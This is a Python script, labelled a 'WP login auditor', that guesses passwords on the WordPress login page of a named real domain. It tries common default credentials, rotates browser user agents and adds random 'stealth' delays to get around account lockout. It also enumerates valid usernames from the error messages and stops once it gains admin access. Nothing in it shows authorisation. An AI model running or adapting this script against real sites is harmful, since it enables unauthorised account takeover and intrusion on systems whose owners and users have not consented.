import requests
import time
import random
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET_URL = "https://apps.everphone.com/wp-login.php"

# Top 5 Most Common WordPress Credentials (Stealth approach - kam requests)
CREDENTIALS = [
    ("admin", "password"),
    ("admin", "admin"),
    ("admin", "123456"),
    ("everphone", "everphone"),
    ("demo", "demo")
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36"
]

def get_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Content-Type": "application/x-www-form-urlencoded"
    }

def attempt_login(username, password):
    session = requests.Session()
    
    try:
        # Step 1: Initial GET to fetch Cookies (WordPress needs testcookie)
        # Yeh step zaroori hai, warna WP bolega "Cookies are blocked"
        print(Fore.YELLOW + f"[*] Handshake: Fetching cookies for {username}...", end="\r")
        session.get(TARGET_URL, headers=get_headers(), verify=False, timeout=10)
        
        # Step 2: Prepare Login Payload
        payload = {
            'log': username,
            'pwd': password,
            'wp-submit': 'Log In',
            'redirect_to': 'https://apps.everphone.com/wp-admin/',
            'testcookie': '1'
        }
        
        # Step 3: Send POST Request (The Attack)
        print(Fore.CYAN + f"[*] Trying: {username}:{password} ...", end="\r")
        resp = session.post(TARGET_URL, data=payload, headers=get_headers(), verify=False, timeout=10)
        
        # --- ANALYSIS (AI Logic) ---
        # Agar login fail hota hai, to page wapas login form dikhata hai.
        # Agar success hota hai, to hum Dashboard par redirect hote hain.
        
        if "dashboard" in resp.url or "wp-admin" in resp.url or "Log Out" in resp.text:
            return True, Fore.GREEN + Style.BRIGHT + f"[!!!] SUCCESS: Credentials Found! -> {username} : {password}"
            
        elif "The password you entered for the username" in resp.text:
            return False, Fore.BLUE + f"[-] Valid Username, Wrong Password: {username}"
            
        elif "Invalid username" in resp.text or "Unknown username" in resp.text:
             return False, Fore.RED + f"[-] Invalid Username: {username}"
             
        else:
             # Kabhi kabhi captcha ya 2FA aa jata hai
             return False, Fore.YELLOW + f"[?] Unknown Response for {username}:{password} (Status: {resp.status_code})"

    except Exception as e:
        return False, Fore.RED + f"[!] Error: {e}"

def start_login_audit():
    print(Fore.CYAN + Style.BRIGHT + f"""
    =======================================================
       WP LOGIN AUDITOR (Smart Session Handling)
       Target: {TARGET_URL}
    =======================================================
    """)
    
    for user, pwd in CREDENTIALS:
        success, msg = attempt_login(user, pwd)
        print(msg)
        
        if success:
            print(Fore.GREEN + "\n[+] Audit Stopped. Access Granted.")
            break
            
        # Stealth Delay (2-4 seconds) to avoid Account Lockout
        time.sleep(random.uniform(2, 4))

    print(Fore.CYAN + "\n[*] Audit Complete.")

if __name__ == "__main__":
    start_login_audit()
